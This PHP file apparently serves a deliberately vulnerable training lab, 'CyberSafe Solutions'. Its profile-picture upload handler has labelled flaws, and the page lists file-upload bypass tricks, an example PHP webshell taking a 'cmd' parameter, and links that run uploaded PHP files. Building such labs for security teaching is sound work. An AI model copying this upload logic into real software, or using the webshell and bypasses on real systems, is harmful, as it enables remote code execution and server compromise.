<?php
session_start();

// Check if user is logged in
if (!isset($_SESSION['user'])) {
    header('Location: login.php');
    exit;
}

$username = $_SESSION['user'];
$message = '';
$error = '';

if ($_FILES && isset($_FILES['profile_picture'])) {
    $file = $_FILES['profile_picture'];
    $fileName = $file['name'];
    $fileTmp = $file['tmp_name'];
    $fileSize = $file['size'];
    $fileError = $file['error'];

    $uploadDir = 'uploads/';

    // Create uploads directory if it doesn't exist
    if (!is_dir($uploadDir)) {
        mkdir($uploadDir, 0755, true);
    }

    // VULNERABILITY 1: Weak file extension check
    $allowedExtensions = ['jpg', 'jpeg', 'png', 'gif'];
    $fileExtension = strtolower(pathinfo($fileName, PATHINFO_EXTENSION));

    // VULNERABILITY 2: Can be bypassed with double extensions
    if (in_array($fileExtension, $allowedExtensions)) {
        // Basic check passed
        $newFileName = $username . '_' . time() . '.' . $fileExtension;
        $destination = $uploadDir . $newFileName;

        if (move_uploaded_file($fileTmp, $destination)) {
            $message = "File uploaded successfully!";
        } else {
            $error = "Error uploading file.";
        }
    }
    // VULNERABILITY 3: No MIME type validation for certain conditions
    elseif ($fileSize < 10000) { // Small files might be allowed
        $newFileName = $username . '_' . time() . '.' . $fileExtension;
        $destination = $uploadDir . $newFileName;

        if (move_uploaded_file($fileTmp, $destination)) {
            $message = "Small file uploaded successfully!";
        } else {
            $error = "Error uploading file.";
        }
    }
    // VULNERABILITY 4: Admin can upload any file type
    elseif ($_SESSION['role'] === 'admin') {
        $newFileName = $username . '_' . time() . '.' . $fileExtension;
        $destination = $uploadDir . $newFileName;

        if (move_uploaded_file($fileTmp, $destination)) {
            $message = "Admin file uploaded successfully!";
        } else {
            $error = "Error uploading file.";
        }
    }
    else {
        $error = "Invalid file type. Allowed: " . implode(', ', $allowedExtensions);
    }
}
?>
<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Upload - CyberSafe Solutions</title>
    <link rel="stylesheet" href="assets/css/style.css">
</head>
<body>
    <!-- Navigation -->
    <nav class="navbar">
        <div class="nav-container">
            <div class="nav-logo">
                <img src="assets/images/logo.webp" alt="CyberSafe Logo" style="height: 40px;">
                <span>CyberSafe Solutions</span>
            </div>
            <div class="nav-links">
                <a href="index.php">Home</a>
                <a href="dashboard.php">Dashboard</a>
                <a href="upload.php">Upload Profile</a>
                <?php if ($_SESSION['role'] === 'admin'): ?>
                    <a href="admin.php" style="color: var(--accent);">Admin Panel</a>
                <?php endif; ?>
                <a href="dashboard.php?logout=1" style="color: var(--danger);">Logout</a>
            </div>
        </div>
    </nav>

    <div class="dashboard">
        <div class="dashboard-header">
            <div class="container">
                <h1>Upload Profile Picture</h1>
                <p>Upload your profile picture (JPG, PNG, GIF allowed)</p>
            </div>
        </div>

        <div class="dashboard-content">
            <div class="container">
                <?php if ($message): ?>
                    <div style="background: #d1fae5; color: #065f46; padding: 15px; border-radius: 8px; margin-bottom: 20px; border-left: 4px solid #10b981;">
                        ✅ <?= $message ?>
                        <?php if (isset($newFileName)): ?>
                            <br><small>File: <?= $newFileName ?></small>
                        <?php endif; ?>
                    </div>
                <?php endif; ?>

                <?php if ($error): ?>
                    <div style="background: #fee2e2; color: #dc2626; padding: 15px; border-radius: 8px; margin-bottom: 20px; border-left: 4px solid #dc2626;">
                        ❌ <?= $error ?>
                    </div>
                <?php endif; ?>

                <div class="upload-form">
                    <h3>📤 Upload Your File</h3>

                    <form method="POST" enctype="multipart/form-data" id="uploadForm">
                        <div class="upload-area" id="uploadArea">
                            <input type="file" name="profile_picture" id="fileInput" style="display: none;" accept=".jpg,.jpeg,.png,.gif">
                            <div style="font-size: 4rem; margin-bottom: 20px;">📁</div>
                            <h4>Drag & Drop your file here</h4>
                            <p>or click to browse</p>
                            <button type="button" class="btn btn-primary" onclick="document.getElementById('fileInput').click()">
                                Choose File
                            </button>
                            <div id="fileName" style="margin-top: 10px; font-weight: bold;"></div>
                        </div>

                        <button type="submit" class="btn btn-success" style="width: 100%;">Upload File</button>
                    </form>
                </div>

                <!-- Upload Bypass Hints -->
                <div class="dashboard-card" style="margin-top: 30px;">
                    <h3>💡 Upload Bypass Hints</h3>
                    <ul>
                        <li>Try double extensions: <code>shell.php.jpg</code></li>
                        <li>Test case sensitivity: <code>shell.PHP</code></li>
                        <li>Use null bytes: <code>shell.php%00.jpg</code></li>
                        <li>Try small file sizes</li>
                        <li>Become admin to bypass restrictions</li>
                        <li>Test MIME type spoofing</li>
                    </ul>

                    <h4>Example Webshell:</h4>
                    <div class="code-block" style="background: #1f2937; color: white; padding: 15px; border-radius: 8px; font-family: monospace;">
                        &lt;?php system($_GET['cmd']); ?&gt;
                    </div>
                </div>

                <!-- Current Uploads -->
                <div class="dashboard-card" style="margin-top: 30px;">
                    <h3>📂 Your Uploaded Files</h3>
                    <?php
                    $uploadDir = 'uploads/';
                    if (is_dir($uploadDir)) {
                        $files = scandir($uploadDir);
                        $userFiles = array_filter($files, function($file) use ($username) {
                            return strpos($file, $username) === 0 && $file !== '.' && $file !== '..';
                        });

                        if (count($userFiles) > 0) {
                            echo '<ul>';
                            foreach ($userFiles as $file) {
                                echo '<li>';
                                echo '<strong>' . $file . '</strong>';
                                echo ' - <a href="' . $uploadDir . $file . '" target="_blank">View</a>';

                                // If it's a PHP file, show execution link
                                if (pathinfo($file, PATHINFO_EXTENSION) === 'php') {
                                    echo ' | <a href="' . $uploadDir . $file . '?cmd=whoami" style="color: var(--danger);">Execute Command</a>';
                                }
                                echo '</li>';
                            }
                            echo '</ul>';
                        } else {
                            echo '<p>No files uploaded yet.</p>';
                        }
                    }
                    ?>
                </div>
            </div>
        </div>
    </div>

    <script>
        // Drag and drop functionality
        const uploadArea = document.getElementById('uploadArea');
        const fileInput = document.getElementById('fileInput');
        const fileName = document.getElementById('fileName');

        fileInput.addEventListener('change', function() {
            if (this.files.length > 0) {
                fileName.textContent = 'Selected: ' + this.files[0].name;
            }
        });

        uploadArea.addEventListener('dragover', function(e) {
            e.preventDefault();
            this.classList.add('dragover');
        });

        uploadArea.addEventListener('dragleave', function() {
            this.classList.remove('dragover');
        });

        uploadArea.addEventListener('drop', function(e) {
            e.preventDefault();
            this.classList.remove('dragover');
            fileInput.files = e.dataTransfer.files;
            fileName.textContent = 'Selected: ' + e.dataTransfer.files[0].name;
        });

        uploadArea.addEventListener('click', function() {
            fileInput.click();
        });
    </script>
</body>
</html>
